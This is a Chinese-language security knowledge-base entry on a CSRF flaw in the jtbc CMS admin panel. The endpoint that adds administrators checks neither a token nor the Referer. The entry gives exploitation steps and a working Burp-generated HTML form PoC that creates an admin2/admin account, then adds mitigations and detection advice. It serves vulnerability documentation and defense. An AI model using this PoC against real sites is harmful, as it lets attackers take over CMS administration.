---
id: web-generic-csrf-jtbc-admin-manage-add-without-token
title: jtbc 后台 /console/account/manage.php?type=action&action=add 添加管理员无 token/Referer 校验：CSRF 直接新增管理员账号
type: scenario
domain: web
path: web/generic/csrf
technique: jtbc-admin-manage-add-csrf
tags:
- php
- jtbc
- cms
- csrf
- admin
- token-missing
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1289
  verified_at: '2026-12-15T05:18:43+08:00'
  notes: 已对照原文与 img/12 核对：manage.php?type=action&action=add 无 token，去 Referer 仍成功，Burp CSRF PoC 与返回 <result status="1" .../> 一致；原文仅称最新版，未设版本；未本地复现。
url: /docs/web/generic/csrf/web-generic-csrf-jtbc-admin-manage-add-without-token/
draft: false
kb_aliases:
- jtbc CSRF 添加管理员
- jtbc admin manage.php CSRF
- 后台添加管理员 CSRF
- 无 token 后台 CSRF
- Burp CSRF PoC
---

## 一句话结论

jtbc 后台添加管理员接口 `POST /console/account/manage.php?type=action&action=add` 只带 `username/password/cpassword/role/email` 五个字段，既没有随机 token/验证码，也不校验 Referer，管理员登录态下任何跨站表单提交即可新增管理员 `admin2/admin`；用 Burp 生成 CSRF PoC 页面让管理员访问，返回 `<result status="1" .../>` 即添加成功。

## 原理

- **接口**：`POST /console/account/manage.php?type=action&action=add`，body：`username=admin2&password=admin&cpassword=admin&role=-1&email=123%40qq.com`。返回 XML：`<result status="1" message="" param=""/>`。
- **缺防护**：对比有防护的 CMS（如 thinkphp 类后台添加管理员请求会带随机 `checkCode`/`verification` 两参数作 token），jtbc 这个请求没有任何一次性 token/验证码；去掉 Referer 头也能成功 → 不存在 CSRF 校验。
- **利用**：攻击者构造自动提交表单（Burp Suite Pro “Generate CSRF PoC” 生成的 HTML）放到第三方页面/诱骗已登录的管理员访问 → 浏览器带 jtbc 后台 Cookie 发 POST → 新管理员被创建 → 攻击者用 admin2/admin 登录后台。
- **为什么成立**：浏览器对跨站表单 POST 自动附带目标域 Cookie；服务端只看 Cookie 会话不做任何来源/令牌校验 → CSRF 成立。

## 触发条件

- 目标运行 jtbc，管理员已登录（同一浏览器会话）。
- 后台 `manage.php?...action=add` 不校验 token、不校验 Referer。
- 管理员访问攻击者页面（或存在 XSS 等触发点）。

## 利用步骤

1. 确认正常添加管理员请求的字段（username/password/cpassword/role/email）。
2. 去掉 Referer 重放仍成功 → 确认无 CSRF 防护。
3. 用 Burp 生成 CSRF PoC HTML（表单 action 指向目标 URL，隐藏域填好）。
4. 诱导管理员访问该页面，观察响应 `<result status="1" .../>`。
5. 用新建账号登录后台。

## PoC

```html
<html>
  <body>
  <script>history.pushState('', '', '/')</script>
    <form action="http://jtbc/console/account/manage.php?type=action&action=add" method="POST">
      <input type="hidden" name="username" value="admin2" />
      <input type="hidden" name="password" value="admin" />
      <input type="hidden" name="cpassword" value="admin" />
      <input type="hidden" name="role" value="-1" />
      <input type="hidden" name="email" value="123@qq.com" />
      <input type="submit" value="Submit request" />
    </form>
  </body>
</html>
```

## 变体与关联

- 同类 CSRF：后台添加管理员/改密码/上传点处 CSRF = getshell（原文提到“后台 CSRF 配合后台漏洞，如任意文件上传+上传点 CSRF = Getshell”）。
- 对照有 token 的例子：thinkphp 类后台 `checkCode`/`verification` 随机参数（原文对比）。
- 边界：若浏览器 SameSite=Lax/Strict Cookie 策略生效，跨站表单 cookie 不带或受限（现代浏览器默认 Lax 对 POST 跨站不发送）。

## 检测与防御

- 修复：加一次性 CSRF token；校验 Origin/Referer；改用 JSON `Content-Type` + 自定义头；SameSite Cookie。
- 检测：后台敏感操作审计、Referer 缺失/跨站、短时间内新增管理员。
- 防御：后台操作二次确认、强口令、权限最小化。
